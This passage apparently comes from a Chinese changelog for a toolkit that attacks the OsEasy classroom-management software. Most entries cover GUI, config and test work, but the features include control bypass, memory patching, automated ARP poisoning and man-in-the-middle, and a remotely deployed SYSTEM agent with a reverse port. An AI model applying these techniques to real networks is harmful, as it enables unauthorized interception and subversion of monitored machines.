- 按注册表顺序对**当前勾选的可用项**跑一轮，再等一个周期跑下一轮；
- 每轮把成功/失败计数推到界面；
- **连续 5 轮全失败自动停**，不会无限打转；
- `stop()` 最多等一个周期就退出；
- 执行函数可注入（`runner=`），单元测试不碰 IOCTL。

### 5. 顺带修的

- `loop.py` 一开始在模块级 `from ...unlock import actions`，与包 `__init__` 形成循环依赖，被 `tools/arch_check.py` 当场拦住 → 改成函数内惰性导入 + 可注入。
- 底部孤立的「步骤等待」并进顶部循环行，页面不再有悬空控件。
- 新增单元测试：周期校验（空/非法/越界）、按轮执行、全失败放弃、空勾选不启动。

### 未在本环境验证的部分

- 布局只在 Linux/xvfb 1500×950 下出图；Windows 上字号与 DPI 不同，实际排布需要现场看一眼。
- 变灰依赖 `actions.survey()` 的探测结果；真机上「驱动装了但没起」等中间态是否被判成不可用，还没有逐项核对。

---

## 59. 菜单与诊断（1.22.3：把两个空壳菜单填成真入口）

改之前「文件」下只有「退出」、「帮助」下只有「关于」——两个菜单名不副实，且都只是窗口 × 的重复。

### 现在是什么

| 菜单 | 项 | 说明 |
|---|---|---|
| 文件 | 保存全部日志 `Ctrl+S` | 按页签顺序找每页的日志面板（`LogPanel` / `LogFanout` / ARP 页的 `panel` / mmpc 页的 `pane.log`），打包成一个 zip；空页面也写进 `index.txt` 标「空」，与「漏收」区分开 |
| | 打开日志目录 | `ensure_log_dir()` 建好 `<程序目录>/logs` 再调系统文件管理器，调不起来就把路径显示出来 |
| | 退出 `Ctrl+Q` | 复用 `on_close`（确认 → 停页签 → 停泵 → 停看门狗） |
| 帮助 | 快捷键一览 | 读 `constants.SHORTCUTS`，与实现同源 |
| | 诊断信息（可复制） | 见下 |
| | 关于 | 版本 + 定位 + 授权，并指向诊断信息 |

### 诊断信息长什么样

```
== OsEasy-ToolKit 诊断信息 ==
版本:     1.22.3
Python:   3.11.2（64 位）
系统:     Windows-10-10.0.26100-SP0
管理员:   是
主题:     vista
打包运行: 否（源码运行）
解释器:   C:\...\python.exe
工作目录: C:\...\OsEasy-ToolKit
日志目录: C:\...\OsEasy-ToolKit\logs

-- 管控组件可用性（10 项）--
可用   键盘放行一次                通道 \\.\Kbd 可用
不可用 网络限制整块清零            设备不存在（驱动未加载）
…
```

中文按两列补齐（`diagnose.pad`），所以终端/记事本里都对齐。

### 顺手修的两个坑

1. **菜单栏有撕下虚线**：`tk.Menu(app)` 的 `tearoff` 默认是 True，菜单栏最左边因此多一条虚线项；改成 `tearoff=False`。
2. **`F5` 不是所有页都能刷**：只有 `refresh()` 的页面（解锁、补丁、ARP …）会执行，其余在状态栏说明「当前页没有可刷新的状态」，不假装成功。

### 自检

新增单元测试：快捷键表不重复且含三条全局键、诊断字段齐全、报告含版本与体检行、`pad()` 按显示宽度补齐。GUI 冒烟新增：菜单栏没有 tearoff、两组菜单标签与条目顺序、`Ctrl+S/Ctrl+Q/F5` 真的绑上、`F5` 在不支持的页返回 False 且状态栏有话说。

### 未在本环境验证的部分

- 「打开日志目录」在 Windows 走 `os.startfile`，本环境（Linux）只验证了 `xdg-open` 分支不会抛。
- 「保存全部日志」的**文件对话框**在冒烟里没有真正点（会卡住无人值守）：测试把对话框换掉，zip 真写出来再解回去校验；命名、索引、空页跳过这些纯逻辑另有单测。

---

## 60. Windows 上的菜单观感（1.22.4：澄清 + 补 DPI 感知）

### 1. 菜单本来就是原生的，问题在别处

Tk 的 Windows 端口用 `CreateMenu / AppendMenu / SetMenu / TrackPopupMenu` 实现菜单，**顶部菜单栏和右键菜单都是 Win32 原生菜单**，不是 Tk 自绘。所以「文件 / 帮助」在两台 Windows 机器上显示的就是系统菜单样式（跟随系统 DPI、深浅色）。

仓库里的 21 张截图是 **Linux/xvfb** 拍的，那里 Tk 只能自绘，配色取自 clam 主题——平灰、方框、字小，看起来确实像老界面。这不是 Windows 上的实际样子。

### 2. 真正让人以为「这是老 Tk 界面」的是 DPI

项目此前**没有声明 DPI 感知**。没声明时 Windows 的做法是：按 96 DPI 画完整个窗口，再位图放大到 125%/150%。结果是文字发虚、菜单边框和字一起变糊——高分屏上尤其明显，观感比任何主题问题都重。

新增 `platform/win/dpi.py`：

| 项 | 内容 |
|---|---|
| 施加时机 | 建任何窗口之前（`shell/launch.py` 里、`ToolKitApp()` 之前） |
| 尝试顺序 | `SetProcessDpiAwarenessContext(PER_MONITOR_AWARE_V2)` → `SetProcessDpiAwareness(2)` → `SetProcessDPIAware()` |
| 配套 | `window.py` 建完根后按真实 DPI 设 `tk scaling`（96→1.333、144→2.0）；**没启用感知就不动**，避免双重放大 |
| 开关 | 环境变量 `OSEASY_NO_DPI=1` 可整体关闭（远程桌面/老机器排障用） |
| 失败处理 | 非 Windows、user32 不可用、三步全失败都只返回 `(False, 原因)`，不影响启动 |

### 3. 为什么不做「资源管理器那种浮层菜单」

Win11 资源管理器右键是 XAML 浮层（`IExplorerCommand`），和 Win32 菜单是两套东西。要复刻只能整窗改用 WinUI/WPF，与现有的 tkinter + ttk 结构冲突，代价远超收益。**要的「vista 主题」其实就是现在的路径**：ttk 已经优先 `vista`，菜单是系统原生。

### 4. 真机验证（windows-latest，run 46463114113）

DPI 感知是 Windows 专属行为，本环境（Linux）无法验证，所以在 runner 上跑了一次探针：

```json
{
  "python": "3.12.x",
  "dpi_before": 96,
  "enable_ok": true,
  "enable_note": "PER_MONITOR_AWARE_V2",
  "dpi_after": 96,
  "scaling": 1.3333
}
```

两点结论：

1. **第一档 API 就生效**：`SetProcessDpiAwarenessContext(-4)` 返回真，说明调用签名（`argtypes=[c_void_p]`、`restype=c_bool`）是对的，不用退化到 shcore 或老 API。
2. runner 本身是 96 DPI，所以 `scaling` 算出来 1.3333（等于 Tk 默认值）——**这正好说明「在 100% 缩放机器上不会改变原有观感」**；换到 144 DPI 就是 2.0，字会跟着变大而不是被位图拉伸。

### 5. 自检

新增单元测试：非 Windows 不宣称启用、`scaling_for` 换算（96/144/0/非法）、**未启用感知时 `apply_scaling` 绝不改 Tk**、环境开关生效。GUI 冒烟新增：`app.dpi_scaling` 存在且在本机为 `None`。

### 未在本环境验证的部分

- DPI 感知只在 Windows 上生效，**本环境（Linux）无法验证真实效果**；三档 API 的回退顺序也只在 Windows 才有意义。
- 高分屏 + 多显示器拖动时 Tk 8.6 不处理 `WM_DPICHANGED`，跨屏拖动后字号可能不重新计算（这是 Tk 的限制，已被 DPI 感知改善但未根治）。若要彻底解决，只能换成支持 per-monitor 的 UI 框架。
## 61. 配置集中化 + 全控件悬停说明（1.23.0）

### 为什么要开一个 config 包

本版一次完成三项改动，顺手把「配置该在哪儿」这件事定死。原来这些值散在七处，
每处都有人踩过：

| 症状 | 原来住哪 |
| --- | --- |
| 改窗口标题要动 GUI 代码 | `app/gui/constants.py` 里 `TITLE = "OsEasy-ToolKit %s — …" % __version__` |
| 改版本号要同时改两处 | `version.py` 与 `pyproject.toml`，靠人眼对齐 |
| 安装目录候选在低层、界面文案在高层 | `core/ospaths.py`（第 0 层）vs `app/gui`（第 4 层） |
| 时间参数散在十几个模块 | `features/preferences/timing.py` 汇总了一半，另一半是裸字面量 |
| 日志配色写死在控件里 | `common/widgets.py` 的 `LOG_TAGS` |
| 没有任何悬停说明 | 全靠标签文字自己解释 |

现在的原则只有一条：**值放 config，逻辑留在原来的层**。config 是第 0 层（`tools/arch_check.py`
的 `LAYERS` 里登记为 0，并额外禁止它依赖任何其它层），所以任何层都能安全引用它，而它不可能
反向把界面或驱动逻辑拖进来。

### 七个文件各管什么

| 文件 | 管什么 | 典型读者 |
| --- | --- | --- |
| `config/app_info.py` | 名称、窗口标题模板、**版本号（唯一来源）**、版本日期、作者、项目主页、用途声明、免责声明 | `version.py`、`constants.py`、关于框、诊断信息 |
| `config/oseasy.py` | 厂商事实：安装目录候选、`core.conf`/`TeaSide.ini` 文件名、关键 exe/dll、MMPC 服务名、驱动名、设备对象路径 | `core/ospaths.py`、补丁页、服务页 |
| `config/ui.py` | 窗口尺寸、主题优先级、字体、日志分级配色、状态栏文案、快捷键表 | `constants.py`、`style/theme.py`、`widgets.py` |
| `config/tooltips.py` | **全部控件的悬停说明**（下面细说） | `shell/hints.py` |
| `config/timings.py` | 18 项可调间隔的出厂默认值（键/标签/范围/说明） | `features/preferences/timing.py` |
| `config/limits.py` | 一次性动作的护栏：日志行数、提示截断长度、截图等待、诊断列宽 | `widgets.py`、`launch.py`、`diagnose.py` |
| `config/paths.py` | 本工具的落盘位置：`logs/`、`outputs/`、缓存目录、环境变量名 |
| `config/agent.py` | SYSTEM Agent 投放默认值：目标端 python 路径、模式、端口、等待、回退（1.23.1 加入） | `diagnose.py`、各处产物路径 |

分工边界（三个容易搞混的地方）：

- **`config/timings.py` vs `features/preferences/timing.py`**：前者是**出厂默认值**（发版才动），
  后者是**运行时那一层**（读写 `prefs.json`、收敛非法值、提供 `get/get_int`）。自检里断言
  `pref_timing.SPECS is timings.SPECS`——同一张表，不是两份拷贝。
- **`config/limits.py` vs `core/limits.py`**：后者是协议层报文上限（9030 的 1023、8045 的 1024，
  是逆向结论），前者是界面与 IO 的护栏，两者不是一个东西，别合并。
- **`config/oseasy.py` vs `core/ports.py`**：端口表带方向与用途，属于协议知识，仍留在 `core/ports.py`。

### 悬停说明：为什么不是「给每个控件挂 Tooltip」

全工具 **790 个控件、318 个交互控件**。如果按常见做法给每个控件挂一个浮动小黄条：

1. 要在几十个文件里各加一行，漏一个就是「有的地方有说明、有的地方没有」，而且以后新加的控件
   还得记得加；
2. 浮动提示会挡住控件、要算位置、要处理多显示器与 DPI，还容易和右键菜单打架；
3. 对话框是运行时才创建的，静态挂载覆盖不到。

所以这里反过来做：**装一次，覆盖全部**。

- 用 `bind_all("<Enter>") / ("<Leave>")` 挂在 `all` 绑定上。Tk 的 all 绑定对**之后才创建**的
  控件（扫描对话框、文件浏览、提示框）同样触发，等于一次安装永久全覆盖。
- 说明文字写在**一个文件** `config/tooltips.py` 里；`shell/hints.py` 只负责「从控件倒推该查
  哪一条」。
- 显示位置位于**最底部**：底部提示条常驻、不遮挡任何东西，与浏览器状态栏观感一致。

查表顺序（五层，从具体到笼统）：

| 顺序 | 表 | 命中什么 |
| --- | --- | --- |
| 1 | `HINTS[页面][控件文字]` | 按钮/勾选/单选的可见文字，以及输入框左边那一格的标签（服务器、端口过滤…） |
| 2 | `COMMON[控件文字]` | 跨页通用文字（清空/保存/刷新/停止…） |
| 3 | `GROUPS[分组标题]` | LabelFrame 标题：组内**任意**控件（含静态标签）的兜底 |
| 4 | `PAGES[页面]` | 整页兜底 |
| 5 | `BY_CLASS[控件类]` | 纯控件类兜底（树/表格/文本区…） |

**静态标签**故意不逐条写：给标签写「服务器 → 服务器」这种回声式说明没有意义。标签悬停时继承
**所在分组**的说明（「网络」这一组在干嘛、「高级参数」这一组管什么），这比回声有用得多。

### 底部提示条：两个变量分工

| 变量 | 谁写 | 用途 |
| --- | --- | --- |
| `app.status` | 各处动作（已保存日志 / 内部错误…） | **事件消息** |
| `app.hint` | `shell/hints.py` | **悬停说明**，前缀「提示：」 |
| `app.bar_text` | 状态栏自己 | 实际显示：`hint or status` |

这样悬停不会把刚发生的错误消息冲掉：鼠标移开 1.2 秒（`hint.restore_ms`，可在「间隔设置」里改）
后提示条变回原消息（平时就是「就绪」）。`<Leave>` 不立刻清空是因为指针从子控件移到父容器
时会先 Leave 再 Enter，清早了会闪一下。

### 覆盖实测

- 交互控件 **318 个，0 个查不到说明**（`tests/gui_smoke.py` 里遍历全部页签逐个 `describe()`，
  缺一个就红）；
- 说明表总量：11 页 + 244 条控件说明 + 23 个页签 + 40 个分组 + 15 条通用 + 12 个控件类 + 8 条菜单；
- 悬停实测（xvfb）：

```text
HOVER 开始抓包          -> 提示：按当前设置开始抓包；raw 模式会用 Npcap 打开网卡。
HOVER 自动 Patch（全部内存补丁） -> 提示：勾上后进程一启动就自动打全部内存补丁，进程重启也不怕。
HOVER 一键全部解锁      -> 提示：勾上全部可用项并立即执行一次，用于快速救急。
HOVER 标签「服务器」    -> 提示：教师端地址 host:port；连接前可先用「扫描局域网…」找。
HOVER 分组「高级参数」  -> 提示：手工指定 MAC、发送间隔与次数：默认值由邻居表与内置节奏给出。
NOTEBOOK 页签（第 1 个）-> 提示：在本机起 9003 服务端：收学生端连接、发命令与截屏。
NOTEBOOK 页签（9030 命令）-> 提示：按命令目录逐条发送：左侧选命令，右侧填参数，底部看回包。
移开鼠标 1.22s 后       -> ''（左边变回「就绪」，中段仍是「主题 clam · Python 3.11.2」）
```

页签的说明为什么要单独处理：页签的 `<Enter>` 落在 Notebook 本体上，具体是哪一个页签得看指针坐标，
所以 `hints.py` 在 Notebook 上额外绑了 `<Motion>`，用 `index("@x,y")` 反查页签文字再查 `TABS`。

README 的截图里底栏左边显示「就绪」而不是某条提示，这是故意的：截图在 xvfb 下
跑，指针固定停在 (0,0)，悬停会命中那一个控件、而且随窗口重建顺序变化，21 张图各显示各的反而像
状态栏坏了。`scripts/shots.py` 给子进程加 `OSEASY_SCREENSHOT=1`，`hints.install()` 见到这个变量
就不装绑定（底栏照常渲染）。

### 顺带修掉的四个历史坑

1. **安装目录候选是畸形字符串**。`core/ospaths.py` 里原来写的是单反斜杠字面量：
   `"C:\Program Files (x86)\Os-Easy\…"` 在 Python 里 `\P`、`\O` 是转义，实际值是
   `C:Program Files (x86)Os-Easy…`——这种路径在真机上**永远不存在**，界面预填与探测都会落空。
   现在值统一在 `config/oseasy.py`（正确转义），自检断言三个候选都不含控制字符且以 `:\` 开头。
2. **分层守卫把「包 import 自己的子模块」误报成循环依赖**。`config/__init__.py` 一旦
   `from oseasy_toolkit.config import app_info`，`arch_check` 会报 `config -> config`。自环不是环，
   已在 `tools/arch_check.py` 的循环检测里跳过；同时 `config/__init__.py` 改成不 eager import
   子模块（谁用谁取，包导入不该顺手拉起七个模块）。
3. **截图指纹不含 `config/`**。标题、配色、状态栏、提示文案现在都由 `config` 决定，如果指纹还是
   只覆盖 `app/gui`，改了 `config/ui.py` 就会「界面变了但截图检查说没过期」。已把
   `oseasy_toolkit/config` 加进 `scripts/shots.py` 的 `FINGERPRINT_DIRS`。
4. **状态栏从 1.22.x 起就没显示过**（做底栏时才发现）。`window.py` 里先 `pack` 了
   `Notebook(expand=True)`、再 `pack` 状态栏，Tk 的 pack 是按顺序分空间的，Notebook 先吃光
   可用空间，底栏只拿到 1x1 贴在 (0,0)——变量里文字一直在变，界面上却什么都看不到，而所有
   断言都只读变量，谁也没发现。现在底栏在 Notebook **之前** pack（`1360x23+0+837`），并加了
   一条冒烟断言 `hint_label.winfo_ismapped() and height >= 10 and width > 200`，这类「装了但
   看不见」的问题以后会直接红。

### 代码结构

```text
oseasy_toolkit/config/            第 0 层，只允许 import 标准库与自身子模块
├── app_info.py   oseasy.py   ui.py   tooltips.py
├── timings.py    limits.py   paths.py
└── __init__.py   只写文档与 __all__，不 eager import 子模块

oseasy_toolkit/app/gui/shell/hints.py   查表 + 悬停事件 + 延后还原（唯一碰 Tk 的地方）
oseasy_toolkit/app/gui/shell/statusbar.py 三段式底栏：提示 / 环境 / 授权
```

消费方的改动都是一行：`constants.TITLE = app_info.title()`、`ospaths.DEFAULT_INSTALL_DIRS =
oseasy.DEFAULT_INSTALL_DIRS`、`timing.SPECS` 从 config 取（并 re-export 保持旧导入可用）、
`widgets.LOG_TAGS = ui.LOG_TAGS`……原有导入路径全部保留，没有破坏性改动。

### 自检

新增两项静态测试 + GUI 冒烟里的悬停断言：

- `配置集中化(config 包/单一来源)`：pyproject 与 `app_info.VERSION` 一致、版本日期不是未来、
  标题由模板拼出、安装目录是规范 Windows 路径、`timing.SPECS is config.timings.SPECS`、
  间隔键名单位后缀与取值范围自洽、DPI 开关与 `paths.NO_DPI_ENV` 是同一个名字；
- `悬停说明表(页签/分组/兜底)`：页面键与真实页签一一对应、每个页签文字都有说明、每条说明非空且
  不是回声、关键项没被误删；
- GUI 冒烟：318 个交互控件逐个 `describe()` 必须非空、悬停后提示条等于表里那句、移开后回到原
  事件消息、内外层页签按指针位置取到各自的说明。

门禁全绿：195 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK、
21 张 README 截图已重拍并与指纹一致。

### 未在本环境验证的部分

- 真机 Windows 上的悬停手感（本项目在 Linux/xvfb 下开发，指针事件是合成的）。`bind_all`
  在 Windows 上行为一致，但「鼠标扫过一整排按钮时状态栏是否跟手」需要在真机上体感确认。
- 双屏 + 125%/150% 缩放下提示条的行高与截断长度（`HINT_MAX_CHARS = 120` 是按 1360 宽窗口估的，
  高 DPI 下可视字符数会变少；如果被截得太狠，改 `config/limits.py` 一个数即可）。
## 62. 真机反馈的两处修复（1.23.1）

### 1. 悬停提示在真机上刷屏：`event.widget` 有时是个字符串

现场日志（Windows + Python 3.8）：

```text
Exception in Tkinter callback
  File "...\oseasy_toolkit\app\gui\shell\hints.py", line 222, in _on_enter
    if not widget.winfo_exists():
AttributeError: 'str' object has no attribute 'winfo_exists'
```

鼠标每划过一次就刷一条——因为 1.23.0 的悬停说明挂在 `bind_all("<Enter>")` 上，而
**`bind_all` 会把所有界面元素的事件都送过来**，其中包括 Tk 自己在 Tcl 侧创建的、
Python 侧根本没有包装对象的那些：

| 元素 | Tk 里的路径 |
| --- | --- |
| ttk 下拉列表的弹出窗 | `ttk::combobox::PopdownWindow` |
| `messagebox` 的对话框 | `.__tk__messagebox*` |
| 菜单、滚动条内部件 | Tcl 内建 |

对这些元素，`event.widget` 是 Tk 路径**字符串**，不是控件对象；直接调 `winfo_exists()`
就抛 `AttributeError`。本工具到处是下拉框，鼠标一划过弹出的列表就报一条，屏幕上很快
就是一片 traceback。

修法（`shell/hints.py`）：所有事件回调统一先过一道收敛

```python
def _widget_of(event):
    widget = getattr(event, "widget", None)
    return widget if isinstance(widget, tk.Misc) else None
```

`_on_enter` / `_on_leave` / `_on_destroy` / `_on_notebook_motion` 全部改用它；拿不到控件
就直接返回（这类元素本来也没有说明可查）。**不是**加 `try/except` 把异常吃掉——那样
真出了别的错也会被吞，而是明确「该事件不属于本面板」。

为什么自检没抓到：`tests/gui_smoke.py` 用 `event_generate` 合成事件，合成的
`event.widget` 永远是真实的控件对象，走不到这条路径。现在补了直调断言：

```python
class _FakeEvent(object):
    def __init__(self, widget):
        self.widget = widget

for _weird in (".ttk::combobox::PopdownWindow", ".__tk__messagebox", None, 123):
    app.hint_bar._on_enter(_FakeEvent(_weird))
    app.hint_bar._on_leave(_FakeEvent(_weird))
    app.hint_bar._on_destroy(_FakeEvent(_weird))
    app.hint_bar._on_notebook_motion(_FakeEvent(_weird))
app.update()          # 任何一条抛异常，冒烟就红
```

### 2. Agent 解释器路径改成可配置的默认值

现场确认机房镜像里的 python 在：

```text
C:\Users\Administrator\AppData\Local\Programs\Python\Python38\python.exe
```

以前这一栏是**空的**，要每次手填；而 SYSTEM 账户解析不到用户目录、也不一定继承 PATH，
留空时 Python 模式几乎必然失败。现在新增 `config/agent.py`：

| 常量 | 值 | prefs 键 |
| --- | --- | --- |
| `PY_EXE_DEFAULT` | `C:\Users\Administrator\AppData\Local\Programs\Python\Python38\python.exe` | `py_exe` |
| `TARGET_MODE_DEFAULT` | `PowerShell` | `mode` |
| `INTERP_DEFAULT` | `auto` | `interp` |
| `PS_FALLBACK_DEFAULT` | `False`（默认关，理由见原注释） | `ps_fallback` |
| `HTTP_PORT_DEFAULT` / `REV_PORT_DEFAULT` / `WAIT_S_DEFAULT` | `8080` / `4444` / `120` | `http_port` / `rev_port` / `wait_s` |

**优先级是 prefs 优先、config 兜底**：`str(prefs.get("py_exe", "") or agent_cfg.PY_EXE_DEFAULT)`。
这样升级包不会把现场已经调过的值覆盖掉，而新装的机器开箱就是可用的。顺带把以前只存
`py_exe` / `ps_fallback` 两项的持久化补全到模式、解释器、两个端口与等待秒数——这些也是
「下次打开还要用」的值，之前每次启动都要重填。

### 自检

- `smoke.py` 的「配置集中化」新增：解释器路径是规范 Windows 绝对路径（不含控制字符、
  以 `.exe` 结尾）、模式在可选值内、端口/等待是纯数字、**config 包的 `__all__` 与目录里
  实际存在的子模块必须一致**（以后加配置文件忘了登记会直接红）；
- `gui_smoke.py` 新增上面那段字符串 widget 回归断言。

门禁全绿：195 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK、
21 张截图与指纹一致。

### 未在本环境验证的部分

- 修复后的悬停效果只在 Linux/xvfb 下验证过「不再抛异常」；Windows 上**下拉列表弹开时
  划过**是否还有别的杂音，需在真机上再复检一遍。
- 预填的解释器路径是按镜像内的实际位置写死。如果别的机房把 Python 装在非
  `Administrator` 账户或别的版本目录下，改 `config/agent.py` 一行即可，或在该页直接改输入框
  （改完会存进 `prefs.json`，下次启动仍使用填入的值）。
## 63. 现场反馈的四条修复（1.23.2）

### 1. ARP 双向不再要求用户「先 ping 一次」

双向（以及中间人）必须知道**网关 MAC**，而邻居表只有「最近通过信」的条目。旧版把这件事
甩回给用户：`双向需要网关 MAC：先 ping 一次网关`。这就是典型的「功能摆在那儿但没人会用」。

新增 `features/discovery/arp.py::resolve_mac(ip, iface, timeout, ping)`，三级手段依次退：

| 顺序 | 手段 | 适用 |
| --- | --- | --- |
| 1 | 查系统邻居表 `mac_of()` | 刚通过信的目标，零延迟 |
| 2 | **主动发一个 ARP 请求**并收应答 | 静默的网关、新开机 |
| 3 | `ping` 一次再查表 | 交换机开了 ARP 抑制/代理时的兜底 |

界面侧：`TargetSection.autofill_macs()` 在**切换场景**、点「网关/教师机/自定 IP」、
以及点「开始投毒」而计划只差 MAC 时自动触发（后台线程，串行最多 1.2 秒/个）。
解析成功写日志 `已解析：网关 10.13.0.1 = B4:D5:…`，失败则明确说明「目标可能关机/不同网段，
或被交换机 ARP 抑制；确认真实 MAC 后可在高级参数手填」。CLI 的 `arp` 子命令同样改成自动解析。

计划文案也跟着改了：`正在自动解析（解析不到就展开高级参数手填）`。

### 2. 目录下载不再是 0 字节空文件

原因很直白：`download()` 对目录也调单文件下载，而 `entry["size"]` 对目录是 **0** ——
`while done < size` 一次都不进，`download()` 认为「0/0 字节」成功返回，磁盘上留下一个空文件。

新增 `Agent.download_dir(remote_dir, local_dir, progress, cancel)`：

1. 先递归 `LS` 走一遍算总字节（多一轮换来真实进度，不是假的 100%）；
2. 再按文件逐个 `download`，建立本地子目录；
3. 环保护：`MAX_DEPTH=64` + visited 集合，防 junction/符号链接把目录配成环。

界面上 `download()` 按选中项分流：目录 → `askdirectory` 选保存位置 → 递归下载，
完成后报告 `目录下载完成 …：N 个文件，X MB`；文件 → 原来的另存为。

### 3. 「向上一层」移到路径左侧（资源管理器样式）

顺序改成 `[↑ 上一层] [路径框 ……] [进入] [刷新]`，路径框 `weight=1` 吃掉剩余宽度。
按钮文字也从光秃秃的 `↑` 改成 `↑ 上一层` —— 原来那个箭头和「命令终端」页的 `↑`（翻历史）
长得一样，容易误认。

### 4. 删除/移动/复制失败终于会说话了

根因在**目标端脚本**，不在界面：

```powershell
# 旧版（PS 模板）
try { Remove-Item -LiteralPath $p -Recurse -Force; Send 'OK' }
catch { Send 'ERR ' + (B64S $_.Exception.Message) }
```

PowerShell 的 `ErrorAction` 默认是 **Continue**：某个文件被占用/无权限时只往错误流打一行、
**不抛异常**，于是 `Send 'OK'` 照发，客户端认为成功，界面什么提示都没有。

三处一起改：

| 层 | 改动 |
| --- | --- |
| PS 脚本 | `MKDIR/RM/REN/CP` 全部加 `-ErrorAction Stop`，并**事后 `Test-Path` 复核终态**：`删除未完成，路径仍存在（被占用或无权限）: …` |
| 客户端 | `Agent.op()` 要求应答第一段是 `OK`，否则抛 `AgentError`（以前原样返回、调用方无条件写「已完成」） |
| 页面 | 失败走 `_op_failed()`：**按钮下方那行灰字变红**写明原因 + 会话日志 + 命令终端；`_explain()` 把「拒绝访问 / being used by another process / Cannot find path」翻成人话并保留原始信息 |

`host.run()` 也加了可选的 `on_error`：文件浏览页的失败不再只写进另一个子页签的日志里
（那正是「看起来毫无反应」的来源）。

### 5. 顺带修的：悬停说明表的重复键

补 `↑ 上一层` 文案时发现自己踩了坑——`HINTS["mmpc"]` 里已经有 `下载`，又增加了一条，
**后写的覆盖先写的**，前一条永远不生效。同一问题还存在于 `GROUPS["网络"]`：解锁页和
OsEasy 配置页都有叫「网络」的分组，字典只能留一份，结果悬停解锁页的「网络」显示的是配置页的说明。

- 重复键：删掉重复项，直接改原条目；
- 跨页重名：新增 `tooltips.GROUP_OVERRIDES = {页面: {分组: 说明}}`，`describe()` 先查它再查
  `GROUPS`；
- 自检：`test_tooltips_no_ambiguity` 用 AST 检查 `tooltips.py` 里**任何** dict 都不得有重复键，
  并断言两页的「网络」覆盖都在且文案不同。这类「静默覆盖一半配置」的问题以后会直接红。

### 自检

新增：

- `Agent 文件操作(失败报错/目录递归下载)`：PS 脚本必须含 ≥6 处 `-ErrorAction Stop` 与
  `Test-Path` 复核；`op()` 对 `""`/`"RMOK"`/`"OKAY?"` 必须抛错；`download_dir` 用假 Agent
  跑「2 个文件 / 8 字节」并检查本地目录结构；A→B→A 的环必须终止；`_explain()` 四条翻译；
- `悬停说明表无歧义(重复键/按页覆盖)`：见上；
- GUI 冒烟：`↑ 上一层` 的 grid 列序号必须 **小于** 路径框；目录下载必须走 `download_dir`
  （^旧版会调单文件下载）；`_op_failed()` 后那行字必须是红字且含原因。

门禁全绿：196 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK、
21 张截图与指纹一致。

### 未在本环境验证的部分

- **ARP 主动解析**只在 Linux 上验证了「参数/降级顺序/不崩」，没有真机 Windows + Npcap 的
  双向投毒闭环；交换机 ARP 抑制场景下 `resolve_mac` 会返回空串并给出提示，这条路径按经验
  写，未实测。
- **目录递归下载**的协议侧（`LS`/`GETB` 往返）在自检里是假 Agent，真实大目录（几千文件、
  多级子目录）的耗时与进度条观感需在机房机器上验证一次。
- **`-ErrorAction Stop` 的报错文案**随 Windows 语言版本不同（中文「拒绝访问」/英文
  "Access is denied"），`_explain()` 两种都认；其他语言会退回原始信息，不会吞掉。
## 64. 1.23.2 只改了 PowerShell 版：Python 版的同一问题（1.23.3）

### 遗漏项

Agent 有两份**独立实现**：`features/agent/templates.py`（PowerShell）与
`features/agent/templates_py.py`（Python）。1.23.2 修「删除/移动/复制失败没有任何提示」时，
只改了 PS 那份，Python 那份一行没动 —— 于是 Python 模式下同样的毛病还在，而且更难看：

| 命令 | Python 版旧行为 | 后果 |
| --- | --- | --- |
| `RM` 删除**不存在**的路径 | `if _isdir` / `elif exists` 两个分支都不进，直接 `_send OK` | 什么都没删，界面报「已删除」 |
| `RM` 删只读文件 | `shutil.rmtree` 抛 `PermissionError` | PS 的 `-Recurse -Force` 能删，Python 模式删不掉 —— 同一个按钮两种结果 |
| `MKDIR/REN/CP` | 完全依赖库自己抛异常，没有终态复核 | 部分失败可能仍回 `OK` |

### 现在两边是同一套语义、同一套文案

| 层 | PowerShell 版 | Python 版 |
| --- | --- | --- |
| 失败即报错 | `-ErrorAction Stop` | 每个操作 `try/except` + `_err()` + `continue` |
| 终态复核 | `Test-Path -LiteralPath` | `os.path.exists` / `os.path.isdir` |
| 路径不存在 | `Remove-Item` 抛 → `ERR 删除失败: …` | 显式 `raise OSError("路径不存在: …")` |
| 只读文件 | `-Force` 自动清属性 | 新增 `_force_remove_tree()`：`onerror` 里 `os.chmod` 后重试，清不掉仍抛原始错误 |
| 文案 | `删除失败 / 删除未完成，路径仍存在（被占用或无权限） / 改名/移动失败 / 复制失败 / 新建目录失败` | 完全相同（`_explain()` 的翻译表对两边通用） |

### 这次是真的跑起来验的

光比对脚本文本不够 —— 上一轮就是「改了 PS 忘了 Python」。新增
`test_agent_python_script_ops`：起一个回环 `AgentSession`，把 `build_py_script()` 生成的
脚本当**子进程真跑**，等它回连，再用同一个 `Agent` 客户端调 `op()`：

```text
MKDIR 新目录            -> OK，目录真的存在
CP / REN / RM           -> OK，文件状态与预期一致
RM 一个不存在的路径     -> ERR（旧版会回 OK）
RM 含只读文件的目录     -> OK（旧版 PermissionError）
```

测试过程里还抓到一处**测试写法**的问题（不是产品问题）：`download_dir` 用 `remote_join` 拼远端
路径、分隔符是 Windows 的反斜杠（远端永远是 Windows），而误把 Linux 的 `/tmp/...` 当作远端根，
代理脚本收到 `\\tmp\\...` 自然找不到。所以「端到端下载」这一段只在 Windows 上跑；递归逻辑本身由
假 Agent 的 `test_agent_file_ops` 覆盖。

### 自检

`smoke.py` 现在有两条互补的 Agent 测试：

| 测试 | 覆盖 |
| --- | --- |
| `Agent 文件操作(失败报错/目录递归下载)` | 脚本**文本**断言（PS 必须有 `-ErrorAction Stop`/`Test-Path`）+ `op()` 判据 + 假 Agent 的递归与环保护 |
| `Python 版 Agent 文件操作(端到端/回环)` | 真子进程 + 真 socket，四个操作的成功/失败双向断言 |

门禁全绿：196 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK、
21 张截图与指纹一致。

### 未在本环境验证的部分

- **PowerShell 版仍然只有文本断言**：Linux 上没有 pwsh，跑不了端到端。PS 与 Python 两边的
  操作语义现在逐条对齐，但「`-ErrorAction Stop` 在真实 Windows 上确实会抛」这一条只能靠
  平台文档与既有经验；真正的验证需要在机房机器上删除一个被占用的文件。
- `_force_remove_tree` 的只读处理在 Linux 上无法复现 Windows 的 ReadOnly 语义（Linux 看目录
  写位），只验证了「不会因只读文件失败」；Windows 上清属性后能否删掉受 ACL 保护的文件，
  取决于 ACL 本身，超出 `chmod` 能力。
## 65. SYSTEM Agent 审计：又找到 6 个 bug（1.23.4）

对 agent 子系统（3253 行）做了一次通读。结论：**有，而且有一个是会
